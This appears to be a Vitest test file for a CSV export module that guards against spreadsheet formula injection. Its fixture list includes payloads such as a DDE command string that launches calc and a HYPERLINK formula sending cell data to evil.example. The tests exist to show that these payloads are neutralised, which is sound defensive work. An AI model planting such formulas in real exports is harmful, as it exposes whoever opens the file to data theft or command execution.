import { describe, expect, it } from "vitest";
import { csvCell, toCsv, toJson } from "./csv.js";

// A minimal RFC 4180 reader, so the test judges what a spreadsheet would read, not the bytes.
function parse(text: string): string[][] {
  const rows: string[][] = [];
  let row: string[] = [];
  let cell = "";
  let quoted = false;
  for (let i = 0; i < text.length; i += 1) {
    const c = text[i] as string;
    if (quoted) {
      if (c === '"' && text[i + 1] === '"') {
        cell += '"';
        i += 1;
      } else if (c === '"') quoted = false;
      else cell += c;
    } else if (c === '"') quoted = true;
    else if (c === ",") {
      row.push(cell);
      cell = "";
    } else if (c === "\r" && text[i + 1] === "\n") {
      row.push(cell);
      rows.push(row);
      row = [];
      cell = "";
      i += 1;
    } else cell += c;
  }
  return rows;
}

const FORMULA = /^[ ]*[=+\-@\t\r]/;

const HOSTILE = [
  "=1+1",
  "=cmd|' /C calc'!A0",
  '=HYPERLINK("http://evil.example/?x="&A1,"click")',
  "+1+1",
  "-2+3",
  "@SUM(1,1)",
  "\t=1+1",
  "\r=1+1",
  "\r\n=1+1",
  "  =1+1",
  " +cmd",
  '=IMPORTXML(A1,"//a")',
  "-1",
  "@",
  "=",
  "+",
  "-",
  "\t",
  "​=1+1",
  "‮=1+1",
  "\u0000=1+1",
  "\u0007@A1",
  "pkg,with,commas",
  'say "hello"',
  "line one\nline two",
  "'already quoted",
  "",
  "plain",
];

describe("csvCell", () => {
  it("prefixes a quote on every cell that starts like a formula, as a spreadsheet would read it", () => {
    for (const h of HOSTILE) {
      const text = toCsv(["a", "b"], [[h, "x"]]);
      const [, row] = parse(text);
      const got = row?.[0] ?? "";
      expect(FORMULA.test(got), JSON.stringify(h)).toBe(false);
      expect(row?.[1]).toBe("x");
      expect(parse(text)).toHaveLength(2);
    }
  });

  it("prefixes formula characters at the start of a cell", () => {
    for (const c of ["=", "+", "-", "@", "|", "\t", "\r", "\n"])
      expect(csvCell(`${c}x`).replace(/^"|"$/g, "")).toMatch(/^'/);
    for (const c of ["a", "1", "#", "/", "("]) expect(csvCell(`${c}x`)).toBe(`${c}x`);
  });

  it("neutralises formula prefixes after semicolons, including when a space or a quote precedes them", () => {
    for (const prefix of ["=", "+", "-", "@", "|", "\t", "\r", "\n"]) {
      const cell = `label; ${prefix};rest`;
      expect(parse(toCsv(["a"], [[cell]]))[1]).toEqual([`label;' ${prefix};rest`]);
    }
    expect(parse(toCsv(["a"], [[';"=;rest']]))[1]).toEqual([`;'"=;rest`]);
    expect(csvCell(";plain;text")).toBe(";plain;text");
    expect(csvCell("tag; severity=low")).toBe("tag; severity=low");
  });

  it("keeps Unicode spacing inside a neutralised cell, including after a semicolon", () => {
    const spaces = ["\u00a0", "\u3000", ...Array.from({ length: 11 }, (_, i) => String.fromCharCode(0x2000 + i))];
    for (const space of spaces) {
      const cells = [`${space}=1`, `label;${space}|x`, `${space}text`, "\n=1"];
      expect(parse(toCsv(["a", "b", "c", "d"], [cells]))[1]).toEqual([
        `'${space}=1`,
        `label;'${space}|x`,
        `${space}text`,
        "'\n=1",
      ]);
    }
  });

  it("writes numbers as numbers, never prefixed, and booleans and nulls plainly", () => {
    expect(csvCell(-12)).toBe("-12");
    expect(csvCell(0.5)).toBe("0.5");
    expect(csvCell(Number.NaN)).toBe("");
    expect(csvCell(true)).toBe("true");
    expect(csvCell(null)).toBe("");
  });

  it("quotes commas, quotes and line breaks, doubles quotes, and replaces control and bidi characters", () => {
    expect(csvCell("a,b")).toBe('"a,b"');
    expect(csvCell('a"b')).toBe('"a""b"');
    expect(csvCell("a\nb")).toBe('"a\nb"');
    expect(csvCell("a‮b")).toBe("a b");
    expect(csvCell("a\u0000b")).toBe("a b");
  });
});

describe("toCsv and toJson", () => {
  it("ends every line with CRLF, writes a fixed header, and pads or trims a row to the header", () => {
    const text = toCsv(
      ["a", "b", "c"],
      [
        ["1", "2"],
        ["1", "2", "3", "4"],
      ],
    );
    expect(text).toBe("a,b,c\r\n1,2,\r\n1,2,3\r\n");
  });

  it("carries the same rows as JSON, strings escaped by JSON and types kept", () => {
    const j = toJson(
      ["name", "n", "ok"],
      [
        ["=1+1", 3, true],
        [null, 0, false],
      ],
    );
    expect(JSON.parse(j)).toEqual([
      { name: "=1+1", n: 3, ok: true },
      { name: null, n: 0, ok: false },
    ]);
    expect(j).not.toMatch(/[<>]/);
  });
});
